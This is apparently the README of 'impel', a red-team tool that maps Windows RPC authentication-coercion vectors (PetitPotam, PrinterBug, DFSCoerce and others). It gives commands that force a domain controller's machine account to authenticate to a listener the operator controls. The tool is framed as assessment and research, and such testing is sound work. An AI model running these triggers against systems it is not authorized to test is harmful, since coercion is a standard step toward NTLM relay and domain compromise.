# impel — RPC coercion surface mapper

Linux-native, impacket-based tooling for **RPC authentication-coercion surface**.
Fingerprints which coercion-capable interfaces (PrinterBug / PetitPotam /
DFSCoerce / ShadowCoerce / EventLog / WSP) are reachable — and on *which* pipes —
then fires a chosen trigger at a listener **you** control to confirm the vector
is live. Red teams map paths; blue teams shrink them.

> **Scope.** impel drives a machine account into authenticating to a listener you
> control, and confirms it happened. It **never relays**. Relaying a coerced auth
> is `ntlmrelayx`'s job and is deliberately out of scope — that separation is what
> keeps impel a surface-assessment + research tool.
>
> The built-in confirmer detects the *connectback* (proof the vector fired). It
> does not complete NTLM or capture a hash. If you want the account name or a
> crackable hash, point the trigger at your own Responder with `validate --external`.

## Install
```bash
pip install impacket rich          # or: pip install -r requirements.txt
```

## Usage
```bash
# Knowledge base
python3 -m impel vectors

# 1) ENUM — fingerprint coercion surface
python3 -m impel enum DC01.reflect.lab -u user -p 'pass' -d reflect.lab
python3 -m impel enum 10.0.0.0/24 --vector MS-EFSR --vector MS-DFSNM \
    -u user -H :<nthash> -d reflect.lab --json > surface.json

# 2) VALIDATE — fire a trigger, confirm connectback to your box (10.0.0.5)
sudo python3 -m impel validate DC01.reflect.lab -L 10.0.0.5 \
    -u user -p 'pass' -d reflect.lab            # all implemented triggers
sudo python3 -m impel validate DC01.reflect.lab -L 10.0.0.5 --vector MS-EFSR \
    -u user -p 'pass' -d reflect.lab

# HTTP/WebDAV coercion form on a high port (no root needed)
python3 -m impel validate DC01 -L 10.0.0.5 --http --http-port 8080 --bind-port 8080 ...

# Bring your own listener (Responder/ntlmrelayx); impel only fires
python3 -m impel validate DC01 -L 10.0.0.5 --external ...
```
Human output → **stderr** (rich). `--json` → **stdout** (clean, pipeable).
`enum`/`validate` exit `0` if surface found / coercion confirmed, `1` if not, `2` on usage error.
Binding `:445` for the SMB connectback needs root — hence `sudo`, `--external`, or `--http` on a high port.

## Triggers implemented
| Vector    | Family       | Method                                          | Backing         |
|-----------|--------------|-------------------------------------------------|-----------------|
| MS-RPRN   | PrinterBug   | RpcRemoteFindFirstPrinterChangeNotificationEx   | impacket native |
| MS-PAR    | PrinterBug*  | RpcAsyncOpenPrinter (opnum 0, UNC printer name) | impacket native |
| MS-EVEN   | EventLog     | ElfrOpenBELW                                    | impacket native |
| MS-EFSR   | PetitPotam   | EfsRpcOpenFileRaw (multi-pipe)                  | inline NDR      |
| MS-DFSNM  | DFSCoerce    | NetrDfsRemoveStdRoot                            | inline NDR      |
| MS-FSRVP  | ShadowCoerce | GetSupportedVersion → SetContext → IsPathShadowCopied | inline NDR |
| MS-WSP    | WSPCoerce    | CPMConnectIn + CPMCreateQueryIn (scope=UNC)     | wspcoerce pkg   |

DFSNM sets a bare `ServerName` (server-side UNC assembly); FSRVP resolves a UNC
`ShareName`. FSRVP on fully-patched hosts may need a `GetSupportedVersion`/
`SetContext` handshake first — on the roadmap. MS-PAR coerces with a single `RpcAsyncOpenPrinter` whose printer name is a UNC.
FSRVP now runs the proper `GetSupportedVersion` → `SetContext` handshake before
the coercion call, enabling it on fully-patched hosts. MS-WSP uses a raw binary
protocol (not DCERPC) over `\pipe\MsFteWds`, driven via FSCTL_PIPE_TRANSCEIVE;
it is disabled by default on Windows Server >=2016 but effective against
workstations. `enum` covers the full 9-vector DB; EVEN6 deferred (unconfirmed primitive).

## Roadmap
- [x] **enum** — coercion-surface fingerprinting
- [x] **validate** — trigger + connectback confirmation (no relay, no hash capture)
- [x] triggers: MS-RPRN, MS-PAR, MS-EVEN, MS-EFSR, MS-DFSNM, MS-FSRVP (w/ handshake), MS-WSP
- [ ] EVEN6 (deferred pending lab confirmation of coercion primitive)
- [ ] **defend** — per-vector mitigation + `netsh rpc filter` generator + Sigma rules
- [ ] WebClient/WebDAV service detection (auto HTTP-coercion eligibility)
- [ ] **defend** — per-vector mitigation + generated `netsh rpc filter` rules + Sigma
- [ ] **research** — EPM full-interface dump + IDL path-parameter candidate hunting
- [ ] relay-viability correlation against signing/EPA posture
